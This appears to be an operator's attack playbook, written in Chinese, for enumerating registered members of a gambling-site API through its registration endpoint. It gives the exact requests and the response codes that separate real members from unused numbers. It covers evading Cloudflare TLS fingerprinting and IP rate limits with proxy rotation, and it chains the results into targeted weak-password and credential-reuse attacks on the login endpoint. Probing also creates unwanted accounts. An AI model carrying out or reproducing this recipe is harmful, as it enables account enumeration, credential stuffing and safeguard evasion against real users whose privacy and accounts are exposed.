## 前置条件
- 目标为自研 Laravel/Sanctum 风格博彩站群会员 API（Cloudflare 前置），匿名可访问 /api/member/register，无 captcha。
- 出网到站点；python urllib 可直连（curl 亦可）。**不要用 python requests** 打 Cloudflare 前置站，TLS 指纹会被断——用 curl 或 urllib。
- 需规避 IP 级限流：注册接口有 per-IP 频率限制，批量枚举时用代理池轮换出口 IP，并控制间隔。

## 指纹
- POST /api/member/register 需要字段：name、phone、password、password_confirmation、qk_pwd、register_site、is_mobile、lang、currency、dial_code。
- 响应体为 {status, code, message, token?}；错误码文案形如 res.api.register.phone_fail（手机号已注册）。
- 前端 JS 里可搜到 regNameFromPhone：账号名 = "t" + 手机号后 11 位（确定性派生），即手机号即用户名。

## 请求
已注册手机号（正信号）：
```
POST /api/member/register
Content-Type: application/json
{"name":"x12345678","phone":"9360066875","password":"Abc12345","password_confirmation":"Abc12345","qk_pwd":"123456","register_site":"https://target182.example.com","is_mobile":1,"lang":"th","currency":"THB","dial_code":"66"}
→ HTTP 400 {"status":"error","code":400,"message":"res.api.register.phone_fail"}
```
未注册手机号（会建号，负信号→但账号被占用）：
```
同上，仅 phone 换成未注册的号（例 9360066876）
→ HTTP 200 {"status":"success","message":"การลงทะเบียนสำเร็จ","token":"..."}
```
name 冲突（与 phone 无关的另一分支）：
```
→ HTTP 422 {"message":"ชื่อผู้ใช้ ไม่สามารถใช้ได้"}
```
登录面（不能枚举，仅作对照）：
```
POST /api/member/phone-login {"phone":"9360066875","password":"wrong"}
→ HTTP 400 {"status":"error","code":400,"message":"账号或密码错误"} （对不存在号亦同，无差异）
```

## 判据
- 400 + message 精确等于 res.api.register.phone_fail ⇒ 该手机号**已注册**（真实会员）。
- 200 + status=success + 有 token ⇒ 该手机号未注册；注意此时**已为其建号**。
- 422 + ชื่อผู้ใช้... ⇒ 只是 name 冲突，与 phone 判断无关，换 name 重试。
- /api/member/phone-login 对存在/不存在号恒 400「账号或密码错误」（文案、时序都无差异）⇒ 登录口令面不可枚举，注册接口才是唯一身份 oracle，推翻了「无用户名枚举 oracle」的旧结论。

## 利用链（枚举出来的手机号怎么用）
1. 每个候选手机号只打一次（打一次就会消耗/建立该号），记录哪些是 phone_fail（真实会员）、哪些是自己建出来的。
2. 真实会员手机号 → 用户名 = "t" + 手机号后 11 位 → 喂给 /api/member/phone-login 做定向弱口令/凭据复用验证。
3. 别指望用 phone-login 本身枚举——它不区分存在与否。

## 失败常见原因
- 用 python requests 直连 → 被 Cloudflare TLS 指纹拦截（改用 curl / urllib）。
- 同一 name 复用导致 422，误判为手机号问题 → 每次换随机 name。
- 同一 phone 连打两次 → 第二次必然 400（首次已建号），造成假阳性 → 每个号只打一次并记账。
- 高频触发 IP 限流（429/空响应）→ 代理轮换 + 降速。
- dial_code/currency/lang 取值不匹配站点会返回其它校验错误，先按站点实际取值构造合法字段，确保只有 phone 分支在变。